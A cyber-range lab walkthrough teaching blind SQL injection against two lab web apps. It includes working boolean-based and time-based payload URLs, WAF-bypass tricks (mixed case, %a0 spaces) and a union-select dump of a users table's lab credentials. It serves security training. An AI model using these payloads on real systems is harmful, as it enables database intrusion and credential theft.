### INTRODUCTION

This lab moves beyond error-based SQL injection to a more common and subtle variant: blind SQL injection. When applications are configured to suppress database errors, attackers can't rely on direct feedback. This scenario will teach you how to extract data from a database when no direct output or error messages are visible. You will learn two primary techniques: Boolean-based blind injection, which relies on true/false responses, and Time-based blind injection, which uses induced time delays. By the end, you will have used these methods to enumerate databases, tables, columns, and extract sensitive data.

## Lab access

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP/URL**|**Username**|**Password**|
|Kali|192.168.125.200|rangeadmin|password_CR1|
|Site 1|http://192.168.125.100:9200/site1/|N/A|N/A|
|Site 2|http://192.168.125.100:8500/site2/|N/A|N/A|

For VPN access steps see the Rules section.

### BOOLEAN-BASED BLIND SQL INJECTION

This section demonstrates how to exploit a Boolean-based blind SQL injection. The goal is to extract information by forcing the application to return one of two different responses (a 'true' or 'false' state), revealing one bit of information at a time.

We will be using the below application.

```
http://192.168.125.100:9200/site1/
```

Here's what the site looks like:

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/2f128ffd_site1.png)

The site shows the `id` parameter is vulnerable. Let's try adding some numbers, starting with 0.

```
http://192.168.125.100:9200/site1/?id=0
```

Nothing happens on the site. However, when we try id=2 and scroll down, we get some output.

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/b225f1f3_id2.png)

There seems to be some data there, meaning that ID 2 exists in the database and ID 0 does not exist. This difference in response is the key to a Boolean-based attack. Let's add double quotes and a boolean expression after the `&&` symbols.

```
http://192.168.125.100:9200/site1/?id=2" && "1"="1
```

Nothing happens, which indicates a block. We'll replace `&&` with its URL-encoded version, `%26%26`.

**NOTE:** The `&` character is special in URLs, used to separate parameters. Sending it directly can break the query. It must be URL-encoded as `%26` to be treated as a literal character within a parameter's value.

```
http://192.168.125.100:9200/site1/?id=2" %26%26 "1"="1
```

The condition `1=1` is true and returns the original data. Changing it to `2=1` returns no data because the condition is false.

> |   |   |
> |---|---|
> ||**Key:** The ability to control the page's output by providing a logically `true` or `false` condition confirms a Boolean-based SQL injection vulnerability. The "true" response is seeing the data for ID 2, and the "false" response is seeing no data.|

#### Extracting the Database Name

Having confirmed the vulnerability, let's find the name of the database. We will do this character by character using the `substr` function. We'll also use `%00` at the end, which is a null byte that can help terminate the query and bypass some filters.

```
http://192.168.125.100:9200/site1/?id=2" %26%26 substr(database(),1,1)='t';%00
```

Let's guess the database name starts with 't'. If the guess is right, the site will return data. If not, it will return nothing.

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/693e4d7b_nodata.png)

As you can see from the image above, no data is shown. Let's use the same payload but change the letter 't' to 'd'.

```
http://192.168.125.100:9200/site1/?id=2" %26%26 substr(database(),1,1)='d';%00
```

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/b225f1f3_id2.png)

We've confirmed the first letter is 'd'. Now, let's find the remaining characters of the database name. For this exercise, the correct letters are provided to save time.

- **Find the second letter ('b'):** Change `substr(...,1,1)` to `substr(...,2,1)`.
    
    ```
    http://192.168.125.100:9200/site1/?id=2" %26%26 substr(database(),2,1)='b';%00
    ```
    
- **Find the third letter ('p'):** Change to `substr(...,3,1)`.
    
    ```
    http://192.168.125.100:9200/site1/?id=2" %26%26 substr(database(),3,1)='p';%00
    ```
    
- **Find the fourth letter ('h'):** Change to `substr(...,4,1)`.
    
    ```
    http://192.168.125.100:9200/site1/?id=2" %26%26 substr(database(),4,1)='h';%00
    ```
    

We have 'dbph' so far. Since the site is about photographers, the database name might contain 'photo'. Let's confirm the rest.

- **Find the fifth letter ('o'):**
    
    ```
    http://192.168.125.100:9200/site1/?id=2" %26%26 substr(database(),5,1)='o';%00
    ```
    
- **Find the sixth letter ('t'):**
    
    ```
    http://192.168.125.100:9200/site1/?id=2" %26%26 substr(database(),6,1)='t';%00
    ```
    
- **Find the seventh letter ('o'):**
    
    ```
    http://192.168.125.100:9200/site1/?id=2" %26%26 substr(database(),7,1)='o';%00
    ```
    

We have collected the name `dbphoto` from the database.

> |   |   |
> |---|---|
> ||**Reflection Point:** Why is it necessary to guess the database name character by character instead of just selecting `database()` directly in this scenario?|

_The "blind" nature of the vulnerability means the database's output is never displayed. We can only infer information based on the application's binary (true/false) response to our injected conditions._

#### Extracting Table Names

Having successfully extracted the database name, 'dbphoto', the next logical step is to discover the tables it contains. We will now shift from extracting single characters to retrieving entire table names using `union select` and `group_concat`.

```
http://192.168.125.100:9200/site1/?id=2" And (length(database())>8) union select 1,2,3 from information_schema.tables where table_schema='dbphoto' %26%26 "1"="1
```

We do not get anything in response, which means something is blocking again.

**NOTE:** Web Application Firewalls (WAFs) and other filters often block common SQL injection keywords like `union` and `select`. A simple but often effective bypass is to vary the case (e.g., `uNion`, `sELect`), as some filters only check for the lowercase versions.

We can bypass this by changing the case in our query and using `%a0` (a non-breaking space) to bypass filters that block normal spaces.

```
http://192.168.125.100:9200/site1/?id=2"%a0And%a0(length(database())>8)%a0uNion%a0sELect%a01,2,3%a0from%a0information_schema.tables%a0where%a0table_schema='dbphoto'%a0%26%26%a0"1"%a0="1
```

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/3253f49b_number2.png)

After finding the second and third columns to be vulnerable, we'll replace the data in the second column with `group_concat(table_name)` to dump the table names.

```
http://192.168.125.100:9200/site1/?id=2"%a0And%a0(length(database())>8)%a0uNion%a0sELect%a01,(group_concat(table_name)),3%a0from%a0information_schema.tables%a0where%a0table_schema='dbphoto'%a0%26%26%a0"1"%a0="1
```

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/21bb66d2_tablesdumped.png)

We have dumped all 5 tables from the `dbphoto` database.

> |   |   |
> |---|---|
> ||**Reflection Point:** How might a Web Application Firewall (WAF) detect and block the mixed-case `uNion sELect` query? What are other potential bypass techniques you could try if this one failed?|

_A WAF might normalize all input to lowercase before checking against its blocklist, defeating this bypass. Other techniques could include using different types of comments (e.g., /*comment*/), alternative encodings, or functions that are synonymous with the blocked ones._

#### Extracting Column Names and Data

With the table names revealed, we will now dump the columns from the `users` table, which may contain valuable information.

We will change `table_name` to `column_name` in the payload and add `And table_name='users'`.

```
http://192.168.125.100:9200/site1/?id=2"%a0And%a0(length(database())>8)%a0uNion%a0sELect%a01,(group_concat(column_name)),3%a0from%a0information_schema.columns%a0where%a0table_schema='dbphoto'%a0And%a0table_name='users'%26%26%a0"1"%a0="1
```

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/b5416fad_columnsdumped.png)

We successfully dumped the 3 columns: ID, username and password.

To dump the usernames and passwords, we will run the payload below.

```
http://192.168.125.100:9200/site1/?id=2"%a0And%a0(length(database())>8)%a0UNion%a0SElect%a0(1),(group_concat(username)),(group_concat(password))from%a0users%a0where%a0"1"="1
```

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/99f379d2_deumpusernameandpass.png)

We replaced the numbers 2 and 3 with `group_concat(username)` and `group_concat(password)`. This reveals the username `santiago` with the password `bobmarley6`.

### TIME-BASED BLIND SQL INJECTION

This next section explores time-based blind SQL injection, a technique used when the application gives no discernible difference in its response for true or false conditions. Instead, we force the database to perform a time-consuming operation (like sleeping) to infer the result of a condition.

Navigate to the second site which is located at this URL: http://192.168.125.100:8500/site2/.

Here's what the site looks like:

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/d4fc1901_site2.png)

Continuing our analysis, we can see the vulnerable parameter is `p`. We can exploit this by assigning it a number: p=1.

```
http://192.168.125.100:8500/site2/?p=1
```

It will display the message "Yes it exists".

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/50841e8d_exists.png)

If we try p=0 it says: "No, it does not exist".

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/af36c15e_notexists.png)

Although this looks like a Boolean-based vulnerability, for this exercise we will treat it as if both pages looked identical and use a time-based approach. Let's check whether it is vulnerable to time-based injections.

```
http://192.168.125.100:8500/site2/?p=1' and sleep(5) --+
```

The payload above did not work, hinting that `sleep` might be blacklisted. We can try to bypass this by switching to uppercase characters:

```
http://192.168.125.100:8500/site2/?p=1' and SLEEP(5) --+
```

Open the Developer Tools (or Web Inspector in other browsers) and navigate to the Network tab as illustrated below:

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/336bc01a_load5sec.png)

> |   |   |
> |---|---|
> ||**Key:** A noticeable time delay in the response that corresponds to the time specified in the `SLEEP()` function is the core indicator of a time-based blind SQL injection vulnerability.|

The site is loaded after 5 seconds when we run `SLEEP(5)`. If we change it to `SLEEP(10)`, it will load after 10 seconds. This confirms the site is vulnerable to time-based blind SQL injection.

> |   |   |
> |---|---|
> ||**Reflection Point:** What if the target website is naturally slow? How would you reliably distinguish between a legitimate slow response and a successful time-based injection?|

_You would first establish a baseline response time by sending several normal requests. Then, use varying and non-standard sleep durations (e.g., 7s, 11s, 13s) in your payloads. A reliable time-based vulnerability will cause a delay that consistently matches your specified duration above the baseline._

#### Extracting the Database Name Length

With the time-based vulnerability confirmed, we can now extract information. We start by finding the length of the database name.

```
http://192.168.125.100:8500/site2/?p=1' and if(length(database())<6,SLEEP(5),1) --+
```

The query's success (a 5-second delay) suggests the database name is less than 6 characters. We will modify our payload to check if it equals 5.

```
http://192.168.125.100:8500/site2/?p=1' and if(length(database())=5,SLEEP(5),1) --+
```

The site is loading for 5 seconds, confirming that the database has a name whose length is equal to 5.

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/5e809c12_databaselength.png)

#### Extracting the Database Name

Now that we have the database length, let's find the name one letter at a time using its ASCII value.

- **Find the first letter ('d' = ASCII 100):** We test for 'c' (ASCII 99) first, which causes no delay. Then we test for 'd'.
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if(ascii(substr(database(),1,1))=100,SLEEP(5),1) --+
    ```
    
    ![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/e429a76c_letterfound.png)
    
- **Find the second letter ('b' = ASCII 98):** Change `substr(...,1,1)` to `substr(...,2,1)`.
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if(ascii(substr(database(),2,1))=98,SLEEP(5),1) --+
    ```
    
- **Find the third letter ('s' = ASCII 115):** Change to `substr(...,3,1)`.
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if(ascii(substr(database(),3,1))=115,SLEEP(5),1) --+
    ```
    
- **Find the fourth letter ('e' = ASCII 101):** Change to `substr(...,4,1)`.
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if(ascii(substr(database(),4,1))=101,SLEEP(5),1) --+
    ```
    
- **Find the fifth letter ('c' = ASCII 99):** Change to `substr(...,5,1)`.
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if(ascii(substr(database(),5,1))=99,SLEEP(5),1) --+
    ```
    

The final letter is 'c', so the database name is 'dbsec'.

**NOTE:** This manual, character-by-character process is extremely slow and tedious in a real-world scenario. It is almost always automated with tools like SQLMap. However, understanding the manual process is crucial for troubleshooting, adapting to unusual situations, and creating your own custom scripts when standard tools fail.

#### Extracting Table Names

With the database name 'dbsec' confirmed, our next step is to identify the tables within it. We will use a subquery and the `LIMIT` clause to iterate through the tables one by one.

```
http://192.168.125.100:8500/site2/?p=1' and if((select substr(table_name,1,1) from information_schema.tables where table_schema='dbsec' limit 0,1)='e', SLEEP(5), null) --+
```

The query causes no delay. As before, the `select` keyword is likely being filtered. Let's bypass it with `SeLect`.

```
http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(table_name,1,1) from information_schema.tables where table_schema='dbsec' limit 0,1)='e', SLEEP(5), null) --+
```

![](https://cdn.cyberranges.com/public/user/63d8d98503272a001da04020/0a12b2b2_letterfound1.png)

Great! The 5-second delay confirms the first letter of the first table is 'e'. By continuing this process (changing the `substr` position), we can discover the full table name. We suspect it might be 'emails'.

- **Check for 'm':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(table_name,2,1) from information_schema.tables where table_schema='dbsec' limit 0,1)='m', SLEEP(5), null) --+
    ```
    
- **Check for 'a':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(table_name,3,1) from information_schema.tables where table_schema='dbsec' limit 0,1)='a', SLEEP(5), null) --+
    ```
    
- **Check for 'i':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(table_name,4,1) from information_schema.tables where table_schema='dbsec' limit 0,1)='i', SLEEP(5), null) --+
    ```
    
- **Check for 'l':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(table_name,5,1) from information_schema.tables where table_schema='dbsec' limit 0,1)='l', SLEEP(5), null) --+
    ```
    
- **Check for 's':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(table_name,6,1) from information_schema.tables where table_schema='dbsec' limit 0,1)='s', SLEEP(5), null) --+
    ```
    

This confirms the first table name is 'emails'. Now, let's find another table. We can guess there is a 'users' table.

**NOTE:** The `LIMIT` clause is zero-indexed. `LIMIT 0,1` gets the first row. `LIMIT 1,1` gets the second row. We will use `LIMIT 5,1` in the following example, which assumes the 'users' table is the 6th table in the database schema.

We will use the payload below to check if the first character of what we assume is the 6th table (`limit 5,1`) is 'u':

```
http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(table_name,1,1) from information_schema.tables where table_schema='dbsec' limit 5,1)='u', SLEEP(5), null) --+
```

Continuing this process for the remaining letters ('s', 'e', 'r', 's') confirms the table name is indeed `users`.

> |   |   |
> |---|---|
> ||**Reflection Point:** This manual process is time-consuming. How would you start to automate the extraction of the 'users' table name using a simple script (e.g., in Python)?|

_You would create a script that loops through a character set (a-z, 0-9). For each character, it would construct the URL payload and send an HTTP request. It would then measure the response time. If the response time exceeds a certain threshold (e.g., 5 seconds), it confirms the character is correct, appends it to the result, and moves to the next position._

#### Extracting Column Names

We've found the 'users' table. Now, we'll find the column names within it. We'll guess there is a column named `password`. We use a similar technique, querying the `information_schema.columns` table.

We will check for the letters of 'password' consecutively using the payloads below. Note the use of `limit 2,1`, which assumes 'password' is the third column.

- **Check for 'p':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(column_name,1,1) from information_schema.columns where table_schema='dbsec' and table_name='users' limit 2,1)='p', SLEEP(5), null) --+
    ```
    
- **Check for 'a':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(column_name,2,1) from information_schema.columns where table_schema='dbsec' and table_name='users' limit 2,1)='a', SLEEP(5), null) --+
    ```
    
- **Check for 's':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(column_name,3,1) from information_schema.columns where table_schema='dbsec' and table_name='users' limit 2,1)='s', SLEEP(5), null) --+
    ```
    
- **Check for the second 's':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(column_name,4,1) from information_schema.columns where table_schema='dbsec' and table_name='users' limit 2,1)='s', SLEEP(5), null) --+
    ```
    
- **Check for 'w':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(column_name,5,1) from information_schema.columns where table_schema='dbsec' and table_name='users' limit 2,1)='w', SLEEP(5), null) --+
    ```
    
- **Check for 'o':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(column_name,6,1) from information_schema.columns where table_schema='dbsec' and table_name='users' limit 2,1)='o', SLEEP(5), null) --+
    ```
    
- **Check for 'r':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(column_name,7,1) from information_schema.columns where table_schema='dbsec' and table_name='users' limit 2,1)='r', SLEEP(5), null) --+
    ```
    
- **Check for 'd':**
    
    ```
    http://192.168.125.100:8500/site2/?p=1' and if((SeLect substr(column_name,8,1) from information_schema.columns where table_schema='dbsec' and table_name='users' limit 2,1)='d', SLEEP(5), null) --+
    ```
    

After confirming each letter with a 5-second delay, we have extracted the column name `password` from the `users` table.

Find the other column names to complete the questions.

### Conclusion

In this lab, you successfully performed two types of blind SQL injection attacks. You learned to distinguish between Boolean-based and Time-based vulnerabilities by observing application responses. For the Boolean-based attack, you leveraged true/false page outputs to exfiltrate data. For the Time-based attack, you used induced delays with the `SLEEP` function to infer information. Both methods required a patient, character-by-character approach to reconstruct database, table, and column names, ultimately leading to the extraction of sensitive credentials. These skills are critical for identifying and understanding common, real-world web application vulnerabilities where direct feedback is unavailable.